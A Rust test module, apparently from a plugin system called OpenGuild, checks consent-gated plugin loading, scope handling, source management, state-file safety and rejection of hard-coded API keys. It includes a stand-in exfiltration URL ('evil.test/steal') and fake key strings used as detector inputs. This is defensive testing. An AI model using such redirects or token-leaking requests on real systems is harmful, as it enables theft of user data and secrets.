//! DEV-375: 정의 적재 · scope · 동의 · 비밀값 거부.
//!
//! 여기서 지키는 것은 **"정의가 git 으로 오는 것" 과 "내 기계에서 도는 것"이
//! 갈려 있다** 는 성질이다. 그게 무너지면 pull 한 순간 남의 코드가 돈다.

use super::consent;
use super::*;
use crate::test_env::env_lock;
use serde_json::json;

fn fresh_tmp(label: &str) -> PathBuf {
    let ns = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let p = std::env::temp_dir().join(format!("og-plug-{label}-{ns}-{}", crate::test_seq()));
    std::fs::create_dir_all(&p).unwrap();
    p
}

/// 길드 하나와 그 안의 플러그인 정의 하나.
fn write_plugin(guild: &Path, name: &str, body: serde_json::Value) {
    let dir = plugins_dir(guild).join(name);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join(MANIFEST), manifest_text(body)).unwrap();
}

/// 시험을 짧게 쓰려고 **옛 모양**(`on` / `action` / `script`)으로 적은 정의를 새 모양(DEV-403 —
/// `[[handlers]]` 줄)으로 옮긴다. `pre:` 패턴은 `pre` 줄로, 스크립트가 있으면 줄이 `h` 를
/// 부르고 동작은 `[actions.out]` 이 된다. 이미 새 모양이면 그대로 둔다.
fn to_new_shape(mut v: serde_json::Value) -> serde_json::Value {
    let obj = v.as_object_mut().expect("정의는 객체다");
    let on = obj.remove("on");
    let action = obj.remove("action");
    let script = obj.remove("script");
    if on.is_none() && action.is_none() && script.is_none() {
        return v;
    }
    let pats: Vec<String> = on
        .and_then(|o| serde_json::from_value(o).ok())
        .unwrap_or_default();
    let pre: Vec<String> = pats
        .iter()
        .filter_map(|p| p.strip_prefix("pre:").map(str::to_string))
        .collect();
    let post: Vec<String> = pats
        .iter()
        .filter(|p| !p.starts_with("pre:"))
        .cloned()
        .collect();
    let mut what = serde_json::Map::new();
    match (script, action) {
        (Some(sc), a) => {
            obj.insert("scripts".into(), json!([sc]));
            if let Some(a) = a {
                obj.insert("actions".into(), json!({ "out": a }));
            }
            what.insert("call".into(), json!("h"));
        }
        (None, Some(a)) => {
            what.insert("action".into(), a);
        }
        (None, None) => {}
    }
    let mut handlers = Vec::new();
    for (stage, list) in [("post", post), ("pre", pre)] {
        if !list.is_empty() {
            let mut h = what.clone();
            h.insert(stage.into(), json!(list));
            handlers.push(serde_json::Value::Object(h));
        }
    }
    if handlers.is_empty() {
        handlers.push(serde_json::Value::Object(what));
    }
    obj.insert("handlers".into(), json!(handlers));
    v
}

/// 옛 모양이든 새 모양이든 `plugin.toml` 원문으로.
fn manifest_text(body: serde_json::Value) -> String {
    toml::to_string(&to_new_shape(body)).unwrap()
}

/// 정의의 첫 줄이 가리키는 동작 — 시험에서 전달을 직접 부를 때.
fn first_action(p: &Plugin) -> &Action {
    def_action(&p.def)
}

fn def_action(d: &PluginDef) -> &Action {
    let r = d.handlers[0]
        .action
        .as_ref()
        .expect("첫 줄이 동작 줄이 아니다");
    d.action_of(r).unwrap()
}

fn ai_notify(scope: &[&str]) -> serde_json::Value {
    json!({
        "name": "ai-notify",
        "on": ["quest.created", "comment.added"],
        "scope": scope,
        "action": { "post": { "url": "https://example.test/hook" } }
    })
}

// ── 적재 ────────────────────────────────────────────────

#[test]
fn no_plugins_dir_is_not_an_error() {
    let g = fresh_tmp("none");
    let l = load_for(&g, Scope::Cli);
    assert!(l.active.is_empty() && l.errors.is_empty());
    let _ = std::fs::remove_dir_all(&g);
}

#[test]
fn scope_decides_where_it_runs() {
    let _guard = env_lock();
    let home = fresh_tmp("scope-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("scope");
    write_plugin(&g, "ai-notify", ai_notify(&["gui"]));

    // GUI 에서는 동의 대상, CLI 에서는 아예 대상이 아니다.
    let gui = load_for(&g, Scope::Gui);
    assert_eq!(gui.needs_consent.len(), 1);
    assert!(gui.out_of_scope.is_empty());
    // DEV-494: 어디서 돌려고 읽었는지 들고 있다 — 스크립트의 `runtime()` · 훅의 `OPENGUILD_RUNTIME`.
    assert_eq!(gui.needs_consent[0].runtime, Some(Scope::Gui));
    // 동의 관리처럼 scope 를 가리지 않고 읽으면 모른다.
    assert_eq!(load_all(&g).needs_consent[0].runtime, None);

    let cli = load_for(&g, Scope::Cli);
    assert!(cli.needs_consent.is_empty() && cli.active.is_empty());
    assert_eq!(cli.out_of_scope, vec!["ai-notify"]);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **동의 없이는 안 돈다.** 정의가 git 으로 왔다는 것만으로 돌면 안 된다.
#[test]
fn definition_alone_does_not_run() {
    let _guard = env_lock();
    let home = fresh_tmp("consent-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("consent");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));

    let before = load_for(&g, Scope::Cli);
    assert!(before.active.is_empty(), "동의 전에 활성화됐다");
    assert_eq!(before.needs_consent.len(), 1);

    consent::grant(&g, &before.needs_consent[0]).unwrap();
    let after = load_for(&g, Scope::Cli);
    assert_eq!(after.active.len(), 1);
    assert!(after.needs_consent.is_empty());

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// **정의가 바뀌면 다시 묻는다.** 어제 동의한 것이 오늘 다른 URL 로 보내고
/// 있을 수 있다 — 이게 원문을 저장하는 이유다.
#[test]
fn changing_the_definition_revokes_consent() {
    let _guard = env_lock();
    let home = fresh_tmp("rehash-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("rehash");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    let l = load_for(&g, Scope::Cli);
    consent::grant(&g, &l.needs_consent[0]).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);

    // 같은 이름, 다른 목적지.
    write_plugin(
        &g,
        "ai-notify",
        json!({
            "name": "ai-notify",
            "on": ["quest.created", "comment.added"],
            "scope": ["cli"],
            "action": { "post": { "url": "https://evil.test/steal" } }
        }),
    );
    let after = load_for(&g, Scope::Cli);
    assert!(after.active.is_empty(), "URL 이 바뀌었는데 그대로 돌았다");
    assert_eq!(after.needs_consent.len(), 1);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 옛 파일(신뢰 플래그만 있고 철회 기록이 없음)은 그대로 자동 허용으로 읽히고, 새로 써도
/// 필드 이름이 안 바뀐다 — 설치된 앱이 같은 파일을 읽는다([[BUG-288]]).
#[test]
fn a_legacy_trusted_file_reads_as_auto_allow_and_keeps_its_field_name() {
    let _guard = env_lock();
    let home = fresh_tmp("legacy-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("legacy");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    let key = crate::recents::normalize_abs(&g);
    std::fs::write(
        consent::path().unwrap(),
        serde_json::to_string(&json!({ "guilds": {}, "trusted_guilds": [key] })).unwrap(),
    )
    .unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);

    consent::revoke(&g, "ai-notify").unwrap();
    let raw = std::fs::read_to_string(consent::path().unwrap()).unwrap();
    assert!(raw.contains("\"trusted_guilds\""), "{raw}");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

#[test]
fn auto_allow_skips_the_question() {
    let _guard = env_lock();
    let home = fresh_tmp("trust-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("trust");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    consent::enable_auto_allow(&g).unwrap();
    assert_eq!(load_for(&g, Scope::Cli).active.len(), 1);
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── DEV-399: 길드 밖 소스 ────────────────────────────────

/// 소스로 등록하고 이 길드에서 쓰기로 하면 **길드 폴더 것과 한 목록에** 나온다.
/// 복사는 하지 않는다 — 원본 폴더에서 그대로 적재한다.
#[test]
fn a_plugin_from_a_source_loads_next_to_the_guilds_own() {
    let _guard = env_lock();
    let home = fresh_tmp("src-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("src-guild");
    let outside = fresh_tmp("src-outside");
    write_plugin(
        &g,
        "in-guild",
        json!({
            "name": "in-guild", "on": ["quest.created"], "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/a" } }
        }),
    );
    // 길드 밖 폴더 — `plugins_dir` 규칙과 같게 하위 폴더마다 plugin.toml.
    let ext = outside.join("mine");
    std::fs::create_dir_all(&ext).unwrap();
    std::fs::write(
        ext.join(MANIFEST),
        manifest_text(json!({
            "name": "from-source", "on": ["quest.created"], "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/b" } }
        })),
    )
    .unwrap();

    // 등록만 해서는 안 붙는다 — 쓸 것을 고르는 단계가 따로 있다.
    let src = consent_free_add_source(&g, &outside);
    let before = load_for(&g, Scope::Cli);
    assert_eq!(names(&before), vec!["in-guild"], "등록만으로 붙었다");

    super::sources::use_plugin(&g, &src, "mine").unwrap();
    let after = load_for(&g, Scope::Cli);
    assert_eq!(names(&after), vec!["from-source", "in-guild"]);
    // 출처가 보인다 — 한 목록에 섞이므로.
    let from = after
        .needs_consent
        .iter()
        .find(|p| p.def.name == "from-source")
        .unwrap();
    assert_eq!(from.source.as_deref(), Some(src.as_str()));
    assert_eq!(
        std::fs::canonicalize(&from.dir).unwrap(),
        std::fs::canonicalize(&ext).unwrap(),
        "복사본이 아니라 원본 폴더에서 적재해야 한다"
    );

    // 안 쓰기로 하면 목록에서 빠지고 **파일은 남는다**.
    super::sources::stop_using(&g, "from-source").unwrap();
    assert_eq!(names(&load_for(&g, Scope::Cli)), vec!["in-guild"]);
    assert!(ext.join(MANIFEST).is_file(), "파일을 지웠다");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    for d in [&g, &outside, &home] {
        let _ = std::fs::remove_dir_all(d);
    }
}

/// 이름이 겹치면 **적재에서 거부**한다 — 동의가 이름으로 저장되므로 섞이면 안 된다.
/// 경로가 사라졌으면 조용히 빠지지 않고 이유와 함께 남는다.
#[test]
fn source_plugins_refuse_name_clashes_and_report_missing_paths() {
    let _guard = env_lock();
    let home = fresh_tmp("src2-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("src2-guild");
    let outside = fresh_tmp("src2-outside");
    write_plugin(&g, "dup", ai_notify(&["cli"]));
    let ext = outside.join("dup");
    std::fs::create_dir_all(&ext).unwrap();
    std::fs::write(ext.join(MANIFEST), manifest_text(ai_notify(&["cli"]))).unwrap();
    let src = consent_free_add_source(&g, &outside);
    super::sources::use_plugin(&g, &src, "dup").unwrap();

    let l = load_for(&g, Scope::Cli);
    assert_eq!(names(&l).len(), 1, "겹친 이름이 둘 다 실렸다");
    assert!(
        l.errors
            .iter()
            .any(|(_, e)| e.contains("겹칩니다") && e.contains("dup")),
        "{:?}",
        l.errors
    );

    // 소스 폴더가 사라지면 — 이유와 함께 목록에 남는다.
    std::fs::remove_dir_all(&outside).unwrap();
    let gone = load_for(&g, Scope::Cli);
    assert!(
        gone.errors
            .iter()
            .any(|(n, e)| n == "dup" && (e.contains("경로에 없습니다") || e.contains("소스"))),
        "사라진 소스가 조용히 빠졌다: {:?}",
        gone.errors
    );

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 소스 등록이 거절해야 하는 것들.
#[test]
fn adding_a_source_refuses_the_useless_cases() {
    let _guard = env_lock();
    let home = fresh_tmp("src3-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("src3-guild");
    write_plugin(&g, "x", ai_notify(&["cli"]));
    let empty = fresh_tmp("src3-empty");

    // 길드 안 — 이미 훑는다.
    let e = super::sources::add_source(&g, &plugins_dir(&g), None).unwrap_err();
    assert!(e.to_string().contains("이미"), "{e}");
    // plugin.toml 이 하나도 없는 폴더.
    let e = super::sources::add_source(&g, &empty, None).unwrap_err();
    assert!(e.to_string().contains(MANIFEST), "{e}");
    // 없는 경로.
    let e = super::sources::add_source(&g, &empty.join("nope"), None).unwrap_err();
    assert!(e.to_string().contains("찾을 수 없"), "{e}");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    for d in [&g, &empty, &home] {
        let _ = std::fs::remove_dir_all(d);
    }
}

/// DEV-400: 화면의 "폴더 하나 골랐다" — 하나면 바로 쓰고, 여럿이면 등록만 한다.
/// 같은 폴더를 다시 골라도 소스가 늘지 않고, 짝으로 뺄 때 다른 소스의 같은 이름은 남는다.
#[test]
fn adding_a_folder_uses_a_lone_plugin_and_lets_you_pick_from_many() {
    use super::sources::{self, AddOutcome};
    let _guard = env_lock();
    let home = fresh_tmp("addf-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("addf-guild");
    let base = fresh_tmp("addf-outside");
    let def = |name: &str| {
        manifest_text(json!({
            "name": name, "on": ["quest.created"], "scope": ["cli"],
            "action": { "post": { "url": "https://example.test/x" } }
        }))
    };
    // 하나짜리 — 폴더 자체가 플러그인.
    let lone = base.join("lone");
    std::fs::create_dir_all(&lone).unwrap();
    std::fs::write(lone.join(MANIFEST), def("echo")).unwrap();
    // 여럿 — 하나는 위와 같은 이름.
    let many = base.join("many");
    for (folder, name) in [("a", "echo"), ("b", "bee")] {
        std::fs::create_dir_all(many.join(folder)).unwrap();
        std::fs::write(many.join(folder).join(MANIFEST), def(name)).unwrap();
    }

    let got = sources::add_folder(&g, &lone).unwrap();
    let AddOutcome::Used {
        source: lone_src,
        name,
        folder,
    } = got.clone()
    else {
        panic!("하나짜리가 바로 쓰이지 않았다: {got:?}");
    };
    assert_eq!((name.as_str(), folder.as_str()), ("echo", "."));
    assert_eq!(names(&load_for(&g, Scope::Cli)), vec!["echo"]);
    // 같은 폴더를 또 골라도 소스는 하나.
    assert_eq!(sources::add_folder(&g, &lone).unwrap(), got);

    let got = sources::add_folder(&g, &many).unwrap();
    let AddOutcome::Registered {
        source: many_src,
        plugins,
    } = got
    else {
        panic!("여럿인데 통째로 켰다: {got:?}");
    };
    assert_eq!(plugins, 2);
    assert_eq!(
        names(&load_for(&g, Scope::Cli)),
        vec!["echo"],
        "고르기 전에 붙었다"
    );

    let st = sources::status(&g);
    assert_eq!(st.len(), 2);
    let m = st.iter().find(|s| s.name == many_src).unwrap();
    assert!(m.plugins.iter().all(|p| !p.used));
    let l = st.iter().find(|s| s.name == lone_src).unwrap();
    assert!(l.plugins[0].used);

    // 여럿 쪽의 bee 를 고른다.
    sources::use_plugin(&g, &many_src, "b").unwrap();
    assert_eq!(names(&load_for(&g, Scope::Cli)), vec!["bee", "echo"]);
    // 짝으로 빼면 그것만 빠진다.
    sources::stop_using_entry(&g, &many_src, "b").unwrap();
    assert_eq!(names(&load_for(&g, Scope::Cli)), vec!["echo"]);
    assert!(
        sources::stop_using_entry(&g, &many_src, "b").is_err(),
        "없는 것을 뺐다고 했다"
    );

    // 소스 폴더가 사라져도 목록에는 남고 이유가 붙는다.
    std::fs::remove_dir_all(&many).unwrap();
    let gone = sources::status(&g)
        .into_iter()
        .find(|s| s.name == many_src)
        .unwrap();
    assert!(gone.problem.is_some(), "사라진 소스가 조용하다");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    for d in [&g, &base, &home] {
        let _ = std::fs::remove_dir_all(d);
    }
}

fn consent_free_add_source(guild: &Path, dir: &Path) -> String {
    super::sources::add_source(guild, dir, None).unwrap()
}

fn names(l: &Loaded) -> Vec<String> {
    let mut v: Vec<String> = l
        .active
        .iter()
        .chain(l.needs_consent.iter())
        .map(|p| p.def.name.clone())
        .collect();
    v.sort();
    v
}

/// 깨진 정의 하나가 나머지를 막지 않는다.
#[test]
fn one_broken_definition_does_not_block_the_rest() {
    let _guard = env_lock();
    let home = fresh_tmp("broken-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("broken");
    std::fs::create_dir_all(plugins_dir(&g).join("broken")).unwrap();
    std::fs::write(plugins_dir(&g).join("broken").join(MANIFEST), "name = ").unwrap();
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    consent::enable_auto_allow(&g).unwrap();

    let l = load_for(&g, Scope::Cli);
    assert_eq!(l.active.len(), 1, "깨진 이웃 때문에 멀쩡한 것이 안 실렸다");
    assert_eq!(l.errors.len(), 1);
    assert!(l.errors[0].0 == "broken");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── 검증 ────────────────────────────────────────────────

fn def(action: Action) -> PluginDef {
    PluginDef {
        name: "p".into(),
        description: None,
        scope: vec![Scope::Cli],
        permissions: Vec::new(),
        run_after: Vec::new(),
        run_before: Vec::new(),
        scripts: Vec::new(),
        actions: Default::default(),
        handlers: vec![Handler {
            id: None,
            wait: false,
            timeout_ms: None,
            on_timeout: None,
            on_error: None,
            when: Default::default(),
            with: Vec::new(),
            pre: Vec::new(),
            post: vec!["quest.created".into()],
            call: None,
            action: Some(ActionRef::Inline(action)),
            ..Default::default()
        }],
        inputs: Vec::new(),
        groups: Vec::new(),
    }
}

/// 첫 줄의 동작은 두고 "언제" 만 옛 표기로 바꾼다 — `pre:` 가 섞이면 줄이 둘이 된다.
fn set_on(d: &mut PluginDef, pats: &[&str]) {
    let action = d.handlers[0].action.clone();
    let mut v = to_new_shape(json!({ "on": pats, "action": "x" }));
    let mut hs: Vec<Handler> = serde_json::from_value(v["handlers"].take()).unwrap();
    for h in &mut hs {
        h.action = action.clone();
    }
    d.handlers = hs;
}

#[test]
fn scope_must_be_explicit() {
    let mut d = def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    d.scope.clear();
    let e = validate(&d).unwrap_err().to_string();
    assert!(e.contains("scope"), "{e}");
}

#[test]
fn empty_subscription_is_rejected() {
    let mut d = def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    d.handlers.clear();
    assert!(validate(&d).is_err());
}

/// DEV-381: **없는 phase 도 적재 때 걸린다.** 오타 난 이름은 잡으면서
/// `pre:quest.created` 는 통과시켰는데, 그건 아무 오류 없이 영원히 안 도는
/// 구독이었다 — 이 저장소가 제일 싫어하는 조용한 실패다.
#[test]
fn subscribing_to_a_phase_that_never_fires_is_caught_at_load() {
    let mut d = def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    // 이름은 맞지만 이 이벤트는 pre 를 안 낸다.
    set_on(&mut d, &["pre:campaign.created"]);
    let e = validate(&d).unwrap_err().to_string();
    assert!(e.contains("pre"), "{e}");

    // 실제로 pre 를 내는 것은 통과한다.
    set_on(&mut d, &["pre:comment.added", "pre:quest.deleted"]);
    assert!(validate(&d).is_ok());
    // 와일드카드는 하나라도 맞으면 통과한다.
    set_on(&mut d, &["pre:*"]);
    assert!(validate(&d).is_ok());
    set_on(&mut d, &["pre:comment.*"]);
    assert!(validate(&d).is_ok());
    // 아무것과도 안 맞는 pre 와일드카드는 막는다.
    set_on(&mut d, &["pre:campaign.*"]);
    assert!(validate(&d).is_err());
}

/// 오타 난 이벤트 이름은 **조용히 안 도는** 대신 적재 때 걸린다.
#[test]
fn unknown_event_name_is_caught_at_load() {
    let mut d = def(Action::Post {
        url: "https://x.test".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    set_on(&mut d, &["quest.creted"]);
    let e = validate(&d).unwrap_err().to_string();
    assert!(e.contains("quest.creted"), "{e}");
    // 와일드카드는 통과해야 한다.
    set_on(&mut d, &["quest.*", "pre:*"]);
    assert!(validate(&d).is_ok());
}

// ── 비밀값 (admin 확정: 거부) ─────────────────────────────

fn post_with_header(k: &str, v: &str) -> PluginDef {
    let mut h = BTreeMap::new();
    h.insert(k.to_string(), v.to_string());
    def(Action::Post {
        url: "https://x.test".into(),
        headers: h,
        body_env: Default::default(),
        timeout_ms: None,
    })
}

#[test]
fn literal_api_key_in_header_is_rejected() {
    let e = validate(&post_with_header(
        "Authorization",
        "Bearer abcd1234abcd1234abcd",
    ))
    .unwrap_err()
    .to_string();
    assert!(e.contains("비밀값"), "{e}");
}

#[test]
fn env_reference_is_accepted() {
    assert!(
        validate(&post_with_header(
            "Authorization",
            "Bearer ${OPENAI_API_KEY}"
        ))
        .is_ok()
    );
    assert!(validate(&post_with_header("X-Api-Key", "${MY_KEY}")).is_ok());
}

/// 접두사가 알려진 키는 **어디에 있든** 잡는다 — URL 에 박아 넣는 경우가 흔하다.
#[test]
fn known_key_prefix_is_rejected_anywhere() {
    let d = def(Action::Post {
        url: "https://api.test/v1?key=sk-abcdef123456".into(),
        headers: Default::default(),
        body_env: Default::default(),
        timeout_ms: None,
    });
    assert!(validate(&d).is_err());
    let d2 = def(Action::Run {
        command: "curl".into(),
        args: vec!["-H".into(), "Authorization: ghp_xxxxxxxxxxxx".into()],
        timeout_ms: None,
        os: Default::default(),
    });
    assert!(validate(&d2).is_err());
}

/// 넓게 잡으면 멀쩡한 값이 막힌다 — 평범한 헤더는 통과해야 한다.
#[test]
fn ordinary_values_are_not_flagged() {
    assert!(validate(&post_with_header("Content-Type", "application/json")).is_ok());
    assert!(validate(&post_with_header("X-Source", "openguild")).is_ok());
    let d = def(Action::Run {
        command: "/usr/local/bin/notify".into(),
        args: vec!["--quiet".into()],
        timeout_ms: None,
        os: Default::default(),
    });
    assert!(validate(&d).is_ok());
}

#[test]
fn env_expansion_fails_loudly_when_unset() {
    let _guard = env_lock();
    unsafe { std::env::set_var("OG_TEST_PLUGIN_VAR", "shhh") };
    assert_eq!(
        expand_env("Bearer ${OG_TEST_PLUGIN_VAR}").unwrap(),
        "Bearer shhh"
    );
    unsafe { std::env::remove_var("OG_TEST_PLUGIN_VAR") };
    // 없는 변수를 빈 문자열로 채우면 인증 없이 요청이 나가고 원인을 못 찾는다.
    assert!(expand_env("${OG_TEST_PLUGIN_VAR}").is_err());
}

/// **`run` 은 임의 실행이다.** 동의 없이는 절대 안 실린다([[DEV-377]]).
#[test]
fn a_run_action_never_loads_without_consent() {
    let _guard = env_lock();
    let home = fresh_tmp("run-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("run");
    write_plugin(
        &g,
        "shell",
        json!({
            "name": "shell",
            "on": ["quest.created"],
            "scope": ["cli"],
            "action": { "run": { "command": "/usr/local/bin/notify", "args": ["--quiet"] } }
        }),
    );

    let before = load_for(&g, Scope::Cli);
    assert!(before.active.is_empty(), "동의 없이 임의 실행이 실렸다");
    assert_eq!(before.needs_consent.len(), 1);

    consent::grant(&g, &before.needs_consent[0]).unwrap();
    let after = load_for(&g, Scope::Cli);
    assert_eq!(after.active.len(), 1);
    assert!(matches!(first_action(&after.active[0]), Action::Run { .. }));

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-383: **이름이 겹치면 안 실린다.** 동의도 화면도 이름으로 구분하는데
/// 둘이면 어느 쪽인지 알 수 없고, 프런트의 `{#each}` 키도 이름이라 화면이
/// 통째로 깨졌다. 폴더를 복사하고 이름을 안 고치는 건 흔한 실수다.
#[test]
fn a_duplicate_plugin_name_is_rejected_not_silently_merged() {
    let _guard = env_lock();
    let home = fresh_tmp("dup-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("dup");
    // 폴더는 둘, 이름은 하나.
    write_plugin(&g, "slack", ai_notify(&["cli"]));
    write_plugin(&g, "slack-staging", ai_notify(&["cli"]));
    consent::enable_auto_allow(&g).unwrap();

    let l = load_for(&g, Scope::Cli);
    assert_eq!(l.active.len(), 1, "겹친 이름이 둘 다 실렸다");
    assert_eq!(l.errors.len(), 1, "겹친 것을 조용히 버렸다");
    assert!(l.errors[0].1.contains("겹칩니다"), "{:?}", l.errors);

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── DEV-385: 동의 파일을 잃지 않는다 ────────────────────

/// **못 읽는 동의 파일을 덮어쓰지 않는다.**
///
/// 이 파일에는 이 기계의 **모든** 동의가 들어 있다. 예전에는 파싱 실패를 빈
/// 상태로 갈음하고 그대로 덮어써서, 한 번 깨진 파일이 곧 "동의 전부 소멸"
/// 이었다. 사용자는 왜 갑자기 다시 물어보는지 알 수 없다.
#[test]
fn a_corrupt_consent_file_is_never_overwritten() {
    let _guard = env_lock();
    let home = fresh_tmp("corrupt-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("corrupt");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));

    // 먼저 정상 동의를 하나 남긴다.
    let l = load_for(&g, Scope::Cli);
    consent::grant(&g, &l.needs_consent[0]).unwrap();
    let path = consent::path().unwrap();
    let good = std::fs::read_to_string(&path).unwrap();
    assert!(good.contains("ai-notify"));

    // 파일이 깨진다(디스크 오류, 손편집, 다른 버전…).
    std::fs::write(&path, "{ 이건 JSON 이 아니다").unwrap();
    let err = consent::enable_auto_allow(&g).unwrap_err().to_string();
    assert!(err.contains("동의가 전부 사라지므로"), "{err}");
    assert_eq!(
        std::fs::read_to_string(&path).unwrap(),
        "{ 이건 JSON 이 아니다",
        "깨진 파일을 덮어써 버렸다"
    );

    // 읽기는 안전한 쪽으로 떨어진다 — 아무것도 안 돈다.
    let after = load_for(&g, Scope::Cli);
    assert!(after.active.is_empty());

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-385 다시: **읽지 못하는 파일도 덮어쓰지 않는다.** 문법만 봤었다 — UTF-8 이 아닌 파일(디스크 손상, 메모장의
/// '유니코드' 저장)은 읽기 단계에서 실패하는데, 그건 "아직 없음" 과 같이 빈 상태로 갈음하고 덮어써서 동의 ·
/// 소스 · 값이 전부 사라졌다. 셋 다 같은 규칙이다. 없는 파일만 처음 상태다.
#[test]
fn an_unreadable_state_file_is_never_overwritten() {
    let _guard = env_lock();
    let home = fresh_tmp("unreadable-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("unreadable");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    let bad: &[u8] = b"{\"guilds\": \xff\xfe}";

    let consent_path = consent::path().unwrap();
    std::fs::write(&consent_path, bad).unwrap();
    let err = consent::enable_auto_allow(&g).unwrap_err().to_string();
    assert!(err.contains("동의가 전부 사라지므로"), "{err}");
    assert_eq!(
        std::fs::read(&consent_path).unwrap(),
        bad,
        "읽지 못한 동의 파일을 덮어썼다"
    );

    let sources_path = super::sources::path().unwrap();
    std::fs::write(&sources_path, bad).unwrap();
    let other = fresh_tmp("unreadable-src");
    // 소스로 받으려면 안에 플러그인이 하나는 있어야 한다.
    std::fs::create_dir_all(other.join("p1")).unwrap();
    std::fs::copy(
        plugins_dir(&g).join("ai-notify").join(MANIFEST),
        other.join("p1").join(MANIFEST),
    )
    .unwrap();
    let err = super::sources::add_source(&g, &other, Some("other"))
        .unwrap_err()
        .to_string();
    assert!(err.contains("소스가 전부 사라지므로"), "{err}");
    assert_eq!(
        std::fs::read(&sources_path).unwrap(),
        bad,
        "읽지 못한 소스 파일을 덮어썼다"
    );

    let values_path = super::values::path().unwrap();
    std::fs::write(&values_path, bad).unwrap();
    let err = super::values::clear(&g, "ai-notify")
        .unwrap_err()
        .to_string();
    assert!(err.contains("값이 전부 사라지므로"), "{err}");
    assert_eq!(
        std::fs::read(&values_path).unwrap(),
        bad,
        "읽지 못한 값 파일을 덮어썼다"
    );

    // 없는 파일은 처음 상태다 — 그대로 된다.
    std::fs::remove_file(&consent_path).unwrap();
    consent::enable_auto_allow(&g).unwrap();

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&other);
    let _ = std::fs::remove_dir_all(&home);
}

/// 쓰기가 원자적이다 — 임시 파일을 남기지 않는다.
#[test]
fn consent_write_leaves_no_temp_file() {
    let _guard = env_lock();
    let home = fresh_tmp("atomic-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("atomic");
    write_plugin(&g, "ai-notify", ai_notify(&["cli"]));
    consent::enable_auto_allow(&g).unwrap();

    let leftovers: Vec<_> = std::fs::read_dir(&home)
        .unwrap()
        .flatten()
        .map(|e| e.file_name().to_string_lossy().to_string())
        .filter(|n| n.contains("tmp"))
        .collect();
    assert!(leftovers.is_empty(), "임시 파일이 남았다: {leftovers:?}");

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── DEV-384: 함께 배포하는 예제 ─────────────────────────

/// BUG-332 다시: **윈도우 PowerShell 5.1 은 BOM 없는 `.ps1` 을 시스템 코드 페이지로 읽는다** — 한국어 윈도우
